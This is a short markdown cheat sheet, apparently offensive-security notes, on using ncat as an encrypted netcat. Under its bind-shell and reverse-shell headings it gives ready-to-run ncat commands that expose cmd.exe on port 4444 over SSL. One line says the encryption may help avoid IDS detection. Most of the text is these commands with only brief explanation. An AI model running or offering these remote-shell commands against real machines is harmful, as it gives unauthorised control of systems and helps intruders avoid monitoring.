## Goals
* Improved, authenticated and encrypted version of nc
* Preferred.
* **Unsecure nc can connect and get shell sessions from unsecured ncat.**

## Direct shell binding
B connects and controls A with SSL encryption enabled, preventing eavesdropping, and possibly even IDS detection
* A - Listen: `ncat --exec cmd.exe --allow B-ip -vnl 4444 --ssl`
* B - Connect and control: `ncat -v A-ip 4444 --ssl`

## Reverse shell binding
B connects to A and be controlled by A.
* A - Listen: `ncat --allow B-ip -vnl 4444 --ssl`
* B - Connect and control: `ncat --exec cmd.exe -v A-ip 4444 --ssl`